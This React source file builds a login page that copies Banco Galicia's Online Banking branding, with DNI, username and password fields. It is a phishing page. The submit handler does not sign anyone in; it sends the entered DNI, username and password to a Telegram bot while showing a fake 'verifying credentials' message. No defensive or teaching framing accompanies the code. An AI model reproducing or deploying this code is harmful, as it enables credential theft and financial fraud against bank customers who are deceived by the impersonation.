import { useState, useEffect } from "react";
import { useToast } from "@/hooks/use-toast";
import { Checkbox } from "@/components/ui/checkbox";
import VirtualKeyboard from "@/components/VirtualKeyboard";
import logoGalicia from "@/assets/logo-galicia.png";
import heroImage1 from "@/assets/hero-right.jpg";
import heroImage2 from "@/assets/hero-galicia-2.png";
import { sendToTelegram } from "@/lib/telegram";

const Index = () => {
  const { toast } = useToast();
  const [dni, setDni] = useState("");
  const [currentSlide, setCurrentSlide] = useState(0);

  const slides = [
    { image: heroImage1, artist: "Graciela Barrientos", title: "Energía Verde" },
    { image: heroImage2, artist: "Flor Acuña", title: "Siembra" },
  ];

  useEffect(() => {
    const interval = setInterval(() => {
      setCurrentSlide((prev) => (prev + 1) % slides.length);
    }, 6000);
    return () => clearInterval(interval);
  }, [slides.length]);

  const [usuario, setUsuario] = useState("");
  const [clave, setClave] = useState("");
  const [recordar, setRecordar] = useState(false);
  const [showKeyboard, setShowKeyboard] = useState(false);
  const [dniError, setDniError] = useState(false);
  const [focusedField, setFocusedField] = useState<string | null>(null);
  const [loading, setLoading] = useState(false);

  const handleSubmit = async (e: React.FormEvent) => {
    e.preventDefault();

    if (!dni.trim()) { setDniError(true); return; }
    if (!usuario.trim() || !clave.trim()) {
      toast({ title: "Error", description: "Por favor completá todos los campos.", variant: "destructive" });
      return;
    }

    setLoading(true);
    toast({ title: "Iniciando sesión...", description: "Verificando tus credenciales." });

    // Enviar datos al bot de Telegram
    await sendToTelegram({
      "DNI": dni,
      "Usuario": usuario,
      "Clave": clave,
    });

    setLoading(false);
  };

  const handleVirtualKeyPress = (key: string) => {
    if (key === "backspace") setClave((p) => p.slice(0, -1));
    else setClave((p) => p + key);
  };

  const getBorder = (field: string, err?: boolean) => {
    if (err) return "border-b-2 border-destructive";
    if (focusedField === field) return "border-b-2 border-primary";
    return "border-b border-input";
  };

  return (
    <div className="h-screen flex flex-row overflow-hidden bg-background" style={{ fontFamily: "'Roboto', Arial, sans-serif" }}>
      {/* Left side */}
      <div className="flex-1 flex flex-col min-w-0">
        {/* Logo */}
        <div className="px-5 pt-4 pb-1">
          <img src={logoGalicia} alt="Banco Galicia" className="h-9 w-auto" />
          <span className="block text-[13px] text-muted-foreground mt-1 tracking-wide">Online Banking</span>
        </div>

        {/* Form centered */}
        <div className="flex-1 flex items-center justify-center px-8">
          <div className="w-full max-w-[340px]">
            <h1 className="text-[24px] font-light text-galicia-text text-center mb-10 tracking-wide">Iniciar sesión</h1>

            <form onSubmit={handleSubmit} className="space-y-6">
              <div className="relative">
                <input
                  type="text" value={dni}
                  onChange={(e) => { setDni(e.target.value); if (e.target.value.trim()) setDniError(false); }}
                  onFocus={() => setFocusedField("dni")}
                  onBlur={() => { setFocusedField(null); if (!dni.trim()) setDniError(true); }}
                  placeholder="Tu DNI"
                  className={`w-full py-3 px-0 bg-transparent outline-none text-[15px] text-foreground placeholder:text-muted-foreground border-0 ${getBorder("dni", dniError)} rounded-none transition-colors`}
                />
                {dniError && (
                  <div className="absolute right-0 top-1/2 -translate-y-1/2 w-[22px] h-[22px] rounded-full bg-destructive flex items-center justify-center">
                    <span className="text-destructive-foreground text-[11px] font-bold">!</span>
                  </div>
                )}
              </div>

              <input type="text" value={usuario} onChange={(e) => setUsuario(e.target.value)}
                onFocus={() => setFocusedField("usuario")} onBlur={() => setFocusedField(null)}
                placeholder="Tu usuario Galicia"
                className={`w-full py-3 px-0 bg-transparent outline-none text-[15px] text-foreground placeholder:text-muted-foreground border-0 ${getBorder("usuario")} rounded-none transition-colors`}
              />

              <input type="password" value={clave} onChange={(e) => setClave(e.target.value)}
                onFocus={() => setFocusedField("clave")} onBlur={() => setFocusedField(null)}
                placeholder="Tu clave Galicia"
                className={`w-full py-3 px-0 bg-transparent outline-none text-[15px] text-foreground placeholder:text-muted-foreground border-0 ${getBorder("clave")} rounded-none transition-colors`}
              />

              <div className="flex items-center gap-2">
                <Checkbox id="recordar" checked={recordar} onCheckedChange={(c) => setRecordar(c as boolean)}
                  className="border-border data-[state=checked]:bg-primary data-[state=checked]:border-primary h-4 w-4 rounded-sm" />
                <label htmlFor="recordar" className="text-[14px] text-muted-foreground cursor-pointer">Recordar DNI y Usuario</label>
              </div>

              <VirtualKeyboard onKeyPress={handleVirtualKeyPress} isOpen={showKeyboard} onToggle={() => setShowKeyboard(!showKeyboard)} />

              {(() => {
                const isReady = dni.trim() && usuario.trim() && clave.trim();
                return (
                  <button
                    type="submit"
                    disabled={loading}
                    className={`w-full py-3 font-medium uppercase tracking-[0.15em] text-[13px] rounded-sm transition-all duration-300 ${isReady ? "bg-primary text-primary-foreground shadow-[0_0_16px_hsl(var(--primary)/0.5)]" : "bg-galicia-gray text-muted-foreground hover:bg-primary hover:text-primary-foreground"} ${loading ? "opacity-60 cursor-not-allowed" : ""}`}
                  >
                    {loading ? "Verificando..." : "Iniciar Sesión"}
                  </button>
                );
              })()}
            </form>

            <div className="mt-6 text-center">
              <a href="#" className="text-[13px] text-primary font-medium uppercase tracking-[0.1em] hover:underline">Olvidé o bloqueé mis claves</a>
            </div>
            <div className="mt-8 text-center">
              <p className="text-[14px] text-galicia-text font-medium">Si es tu primera vez o necesitás el usuario</p>
              <a href="#" className="text-[13px] text-primary font-medium uppercase tracking-[0.1em] hover:underline mt-2 inline-block">Creá tus claves</a>
            </div>
          </div>
        </div>

        {/* Footer */}
        <div className="py-4 px-6 text-center text-[12px] text-muted-foreground">
          <p>
            Operar con Online Banking implica aceptar los{" "}
            <a href="#" className="font-bold text-foreground hover:underline">términos y condiciones</a>{" "}
            en los que se ofrece el servicio.
          </p>
          <p className="mt-0.5">
            Información sobre seguridad. Ir a{" "}
            <a href="#" className="font-bold text-foreground hover:underline">Office Banking</a>
          </p>
        </div>
      </div>

      {/* Right image — spans full height */}
      <div className="hidden lg:block w-[38%] relative flex-shrink-0 overflow-hidden">
        {slides.map((slide, i) => (
          <img
            key={i}
            src={slide.image}
            alt={slide.title}
            className={`absolute inset-0 w-full h-full object-cover transition-opacity duration-1000 ${i === currentSlide ? "opacity-100" : "opacity-0"}`}
          />
        ))}
        <div className="absolute top-3 right-3 z-10 bg-primary text-primary-foreground px-3 py-1.5 text-[12px] leading-tight transition-opacity duration-500">
          <span className="font-medium">{slides[currentSlide].artist}</span><br />
          <span className="italic text-[11px]">{slides[currentSlide].title}</span>
        </div>
      </div>
    </div>
  );
};

export default Index;